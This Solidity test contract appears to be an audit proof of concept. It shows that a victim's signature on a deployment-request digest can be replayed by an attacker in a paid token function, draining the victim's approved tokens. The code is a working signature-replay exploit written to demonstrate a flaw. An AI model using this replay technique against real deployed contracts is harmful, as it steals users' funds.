// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_432_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address attacker = address(0xBEEF);
        uint256 victimPk = 0xA11CE;
        address victim = vm.addr(victimPk);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Normal owner configuration: standard payment token + cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim approves protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a deployment-request digest (normal off-chain action)
        bytes32 pid = keccak256("fresh-project");
        string memory proposal = "base64proposal";
        string memory serverURL = "https://server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the same digest in the PAID createAgentWithTokenWithSig
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), serverURL, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim should be charged");
    }
}
